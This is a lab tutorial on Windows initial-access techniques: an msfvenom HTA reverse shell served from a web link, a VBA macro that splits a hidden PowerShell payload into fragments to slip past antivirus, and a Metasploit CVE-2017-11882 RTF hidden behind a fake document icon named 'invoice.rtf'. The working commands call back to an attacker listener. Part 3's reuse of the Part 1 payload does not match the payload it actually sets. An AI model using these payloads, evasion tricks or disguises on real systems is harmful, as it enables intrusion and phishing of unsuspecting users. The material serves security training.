# Payload Generation & HTA Delivery

> **Lab Purpose:** Demonstrate how an HTA payload can be generated, hosted on a web server, and executed to establish a reverse shell in a controlled and authorized lab environment.

---

# 📌 Quick Summary

Generate a malicious **`.hta`** file using **`msfvenom`**, host it on a web server, then send the download link to the target. When the target opens the file, **`mshta.exe`** executes the embedded PowerShell payload, which initiates a reverse shell connection back to the attacker's listener.

---

# 1. What is an HTA File?

**HTA (HTML Application)** is a Windows application format (`.hta`) that executes with **full user privileges** instead of running inside a browser sandbox.

Unlike a normal HTML page, an HTA file is executed by **`mshta.exe`**, a legitimate Windows binary that can run scripting languages such as:

- VBScript
- JScript
- PowerShell

Because it executes as a local application, it has access to the same permissions as the currently logged-in user.

---

## HTA Characteristics

| Feature | Details |
|----------|----------|
| **Extension** | `.hta` |
| **Executed by** | `mshta.exe` |
| **Included with** | Microsoft Windows |
| **Security Model** | Full Trust (No Browser Sandbox) |
| **Supported Scripts** | VBScript, JScript, PowerShell |
| **Available On** | Windows 10 / Windows 11 |

> **Why does this matter?**
>
> A normal **`.html`** file is restricted by the browser's security sandbox, whereas an **`.hta`** file is treated as a native Windows application and can execute commands directly on the system.

---

# 2. Generate the HTA Payload

```bash
sudo msfvenom -p windows/shell_reverse_tcp \
LHOST=<attacker-ip> \
LPORT=<attacker-listener-port> \
-f hta-psh \
-o /var/www/html/file.hta
```

---

## Command Breakdown

| Option | Description |
|---------|-------------|
| `-p windows/shell_reverse_tcp` | Generates a Windows Reverse TCP shell payload |
| `LHOST` | The attacker's IP address (callback destination) |
| `LPORT` | The listening port on the attacker's machine |
| `-f hta-psh` | Outputs the payload as an HTA file containing an embedded PowerShell script |
| `-o /var/www/html/file.hta` | Saves the generated payload into the web server's document root |

---

## What Happens?

The generated HTA file contains an embedded **PowerShell** script.

When the victim executes the file:

```text
mshta.exe
      │
      ▼
Embedded PowerShell
      │
      ▼
Reverse TCP Connection
      │
      ▼
Attacker Listener
```

As soon as the connection is established, the attacker receives a reverse shell.

---

# 3. Hosting the Payload

Since the HTA file is stored inside the web server's root directory:

```text
/var/www/html/file.hta
```

it becomes accessible through:

```text
http://<attacker-ip>/file.hta
```

This URL is sent to the victim as the delivery method.

---

# 4. Victim Execution Process

Once the victim accesses the link:

1. The victim clicks the URL.
2. The browser downloads (or opens) the **`.hta`** file.
3. Windows may display a security warning.
4. If the user allows execution, **`mshta.exe`** launches the file.
5. The embedded PowerShell payload starts.
6. A reverse TCP connection is created.
7. The attacker receives an interactive shell.

---

# 5. Why Can Microsoft Edge Deliver HTA Files?

Modern versions of **Microsoft Edge** can still be used as the delivery mechanism for HTA files.

Although **Internet Explorer** has been retired, Windows still includes:

- **`mshta.exe`**
- The **MSHTML (Trident)** rendering engine

Therefore, the execution chain remains functional on modern Windows systems.

The browser's role is only to **download or launch** the file.

The actual execution is performed by:

```text
mshta.exe
```

Recent malware campaigns (such as **DRILLAPP**) have demonstrated that HTA-based execution remains viable on current Windows versions.

---

# 6. Attack Flow

```text
                     HTA Delivery Attack Flow

┌───────────────────┐                     ┌────────────────────┐
│     Attacker      │                     │       Victim       │
└─────────┬─────────┘                     └─────────┬──────────┘
          │                                         │
          │ Generate file.hta                       │
          │                                         │
          │ Host on Web Server                      │
          │                                         │
          ├────────────── HTTP Link ───────────────►│
          │                                         │
          │                                         │ Click Link
          │                                         ▼
          │                                  Download/Open HTA
          │                                         │
          │                                         ▼
          │                                  mshta.exe Executes
          │                                         │
          │                                         ▼
          │                                Embedded PowerShell
          │                                         │
          │◄──────────── Reverse TCP ───────────────┤
          │                                         │
          ▼                                         ▼
   Interactive Shell                      PowerShell Running
```

---

# Key Takeaways

- HTA (**HTML Application**) is executed by **`mshta.exe`**, not by the web browser.
- HTA files execute with the **current user's privileges**.
- **`msfvenom`** can generate HTA payloads that wrap PowerShell reverse shells.
- Hosting the payload on a web server allows delivery through a simple HTTP link.
- Once executed, the payload connects back to the attacker's listener, creating a reverse shell.
- Despite Internet Explorer's retirement, **HTA execution is still supported on modern Windows systems**.

# Part 2 — Payload Splitting & Word Macro Execution

> **Lab Purpose:** Explain how a PowerShell payload can be divided into multiple VBA string fragments and executed through a Microsoft Word macro during an authorized security assessment. This section is intended **for educational purposes and authorized security testing only.**

---

# 📌 Quick Summary

Instead of storing one long PowerShell command—which is easier for antivirus (AV) and Endpoint Detection & Response (EDR) solutions to identify—the payload is divided into multiple small string fragments.

Each fragment is stored separately inside a **VBA macro**. When the document is opened and macros are enabled, the macro concatenates all fragments into the original command and executes it.

This technique attempts to reduce simple signature-based detection by avoiding one large, recognizable command string.

---

# 1. Why Split the Payload?

When generating a VBA payload (for example, with `msfvenom -f vba`), the resulting PowerShell command is typically produced as **one very long string**.

Many security products scan Office macros for long, recognizable PowerShell commands or encoded payloads.

Instead of storing one continuous command, the payload can be divided into many smaller pieces.

Example concept:

```python
payload = "powershell.exe -nop -w hidden -e aQBlAHgAKABpAHcAcgAgAGgAdAB0AHAA..."
n = 50

for i in range(0, len(payload), n):
    print('Str = Str + "' + payload[i:i+n] + '"')
```

The script divides the payload into fixed-length chunks (approximately 50 characters each), making every line appear as an ordinary text string inside the macro.

---

## Why Does Payload Splitting Help?

| Single Long String | Multiple Small Strings |
|--------------------|-------------------------|
| Easier for signature-based detection | Less obvious as individual fragments |
| Common detection pattern | Fragments only become meaningful after concatenation |
| Entire command appears in one location | Payload is distributed across many VBA lines |

> **Note:** Modern security solutions inspect VBA behavior in addition to static signatures. Payload splitting may reduce simple signature matching but does **not** guarantee bypassing antivirus or EDR products.

---

# 2. What Does "Embedded" Mean?

The payload is stored **inside the Microsoft Word document itself**.

There is no separate executable or PowerShell script downloaded at runtime.

Instead, the macro contains the encoded command as multiple VBA string variables.

Typical document formats include:

- `.docm`
- `.doc`

Because the payload exists entirely within the document, it is referred to as an **Embedded Macro**.

---

# 3. Macro Structure

A simplified VBA macro follows this general workflow:

```vba
Sub AutoOpen()
    test1
End Sub

Sub Document_Open()
    test1
End Sub

Sub test1()

    Dim Str As String

    Str = ""

    Str = Str + "powershell.exe -nop -w hidden -e "
    Str = Str + "EMAVQBhAGcAQBqAE4ANgA4ADQAMQBxAE0AdAA3..."
    Str = Str + "AyWb+RAHQAYgBDAFUAQbDAFUAZABZAGgANgBc..."

    ' Additional payload fragments...

    CreateObject("Wscript.Shell").Run Str

End Sub
```

---

## Macro Components

| Component | Purpose |
|-----------|---------|
| `AutoOpen` | Executes automatically when the document opens (if macros are enabled) |
| `Document_Open` | Executes when the document is opened |
| `test1()` | Builds the complete PowerShell command |
| `Str = Str + "..."` | Appends each payload fragment to the final string |
| `CreateObject("Wscript.Shell").Run Str` | Executes the reconstructed command |

---

## Important PowerShell Parameters

| Parameter | Description |
|-----------|-------------|
| `-w hidden` | Starts PowerShell with the console window hidden |
| `-e` | Indicates that the following content is Base64-encoded |

---

# 4. What Happens When the Victim Opens the Word Document?

The execution process is illustrated below.

### Step 1 — Document Opens

The user opens the Word document.

By default, Microsoft Word disables macros and displays a security warning.

```text
Active Content Disabled
```

---

### Step 2 — User Enables Macros

The user must manually click:

```text
Enable Content
```

Without this action, the VBA macro will **not** execute.

---

### Step 3 — Macro Starts

Once macros are enabled:

- `AutoOpen`
- or `Document_Open`

automatically calls:

```text
test1()
```

---

### Step 4 — Payload Reconstruction

The macro concatenates all string fragments:

```text
Chunk 1
      +
Chunk 2
      +
Chunk 3
      +
...
      ▼
Complete PowerShell Command
```

---

### Step 5 — PowerShell Executes

After reconstruction, the macro executes the complete command.

Because the command uses:

```text
-w hidden
```

the PowerShell console window is hidden from the user.

---

### Step 6 — Reverse Shell Connection

The embedded PowerShell command initiates a reverse TCP connection to the attacker's configured:

- IP Address (`LHOST`)
- Port (`LPORT`)

If a listener is waiting, the reverse shell session is established.

---

# 5. Execution Flow

```text
                   Word Macro Execution Flow

┌────────────────────────────┐
│     Victim Opens File      │
└──────────────┬─────────────┘
               │
               ▼
      Microsoft Word Opens
               │
               ▼
     Security Warning Appears
               │
               ▼
   User Clicks "Enable Content"
               │
               ▼
   AutoOpen / Document_Open
               │
               ▼
          test1() Executes
               │
               ▼
    Join All Payload Fragments
               │
               ▼
  Reconstruct PowerShell Command
               │
               ▼
 Execute via Wscript.Shell.Run
               │
               ▼
 PowerShell Starts (Hidden Window)
               │
               ▼
 Reverse TCP Connection Established
               │
               ▼
     Attacker Receives Shell
```

---

# 6. Important Notes

> **Protected View**
>
> If the document opens in **Protected View**, the embedded macro will not execute until the user explicitly enables editing and allows macros.

> **Group Policy Restrictions**
>
> Many organizations disable Office macros through **Group Policy** or Microsoft security policies. In these environments, the macro cannot execute.

> **User Interaction Required**
>
> This technique depends on the user choosing to enable macros. It is **not** an exploit for a software vulnerability.

---

# Key Takeaways

- Long PowerShell commands are easier for signature-based security tools to recognize.
- Splitting the payload into multiple VBA strings reduces the visibility of a single continuous command.
- The payload is **embedded inside the Word document** rather than downloaded during execution.
- `AutoOpen` and `Document_Open` automatically invoke the macro after macros are enabled.
- The macro reconstructs the original PowerShell command before executing it.
- Execution requires **user interaction**, specifically enabling macros within Microsoft Word.
- Modern AV and EDR products analyze both VBA behavior and PowerShell execution, making this technique detectable despite payload splitting.

# Part 3 — Building the Payload & Hiding It in Word (CVE-2017-11882)

> **Part 3:** How the RTF payload is built and embedded in a Word file as a fake icon.  
> *For authorized security testing and educational purposes only.*

---

# 📌 Quick Summary

Use the `office_ms17_11882` module in **Metasploit** to create an **RTF** file containing a payload. Then embed this RTF inside a Microsoft Word document as an **OLE (Object Linking and Embedding)** object and display it as a normal-looking icon. When the victim clicks the icon, the exploit is triggered and a **Meterpreter** session connects back.

> **We use the payload generated in Part 1:**
>
> ```bash
> msfvenom -p windows/shell_reverse_tcp \
> LHOST=<attacker-ip> \
> LPORT=<attacker-listener-port> \
> -f hta-psh \
> -o /var/www/html/file.hta
> ```

---

# 1. Generate the Malicious RTF

```bash
msfconsole

use exploit/windows/fileformat/office_ms17_11882

set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST <your-ip>
set LPORT <your-port>
set FILENAME invoice.rtf

run
```

---

## What This Does

- Uses **CVE-2017-11882**, a **buffer overflow** vulnerability in the Microsoft Office **Equation Editor**.
- Targets vulnerable versions of **Microsoft Office 2007, 2010, 2013, and 2016**.
- Generates an **RTF** document named `invoice.rtf`.
- The generated RTF contains a **malicious OLE object** that triggers the vulnerability when opened on a vulnerable Office installation.

---

# 2. Embed It in Word and Hide It as an Icon

## Steps

1. Open a new **Microsoft Word** document.
2. Go to **Insert → Object**.
3. Select the **Create from File** tab.
4. Browse and choose `invoice.rtf`.
5. **Enable** **Display as icon**.
6. Click **OK**.
7. Right-click the icon and select **Change Icon**.
8. Replace it with a familiar-looking icon (such as a **PDF**, **Word**, or **Image** icon).

---

## Why Do This?

The victim sees what appears to be a normal embedded document.

However, when the icon is opened, Microsoft Word loads the embedded **RTF** object. On vulnerable systems, the **Equation Editor** processes the object, the vulnerability is triggered, and the payload executes.

---

# 🧠 What Happens in the End

```text
Victim Opens Word Document
            │
            ▼
Clicks Embedded Icon
            │
            ▼
Embedded RTF Opens
            │
            ▼
Office Loads Equation Editor
            │
            ▼
CVE-2017-11882 Buffer Overflow
            │
            ▼
Payload Executes
            │
            ▼
Reverse Meterpreter Session
            │
            ▼
Attacker Gains Control
```

---

# 📌 Difference from Part 2 (VBA Macro)

| Part 2 (VBA Macro) | Part 3 (CVE-2017-11882) |
|--------------------|-------------------------|
| Requires Office macros | Does **not** require macros |
| Depends on the user enabling macros | Exploits a software vulnerability |
| Uses VBA code | Uses the Equation Editor vulnerability |
| User usually sees a macro warning | The user may not notice anything unusual |
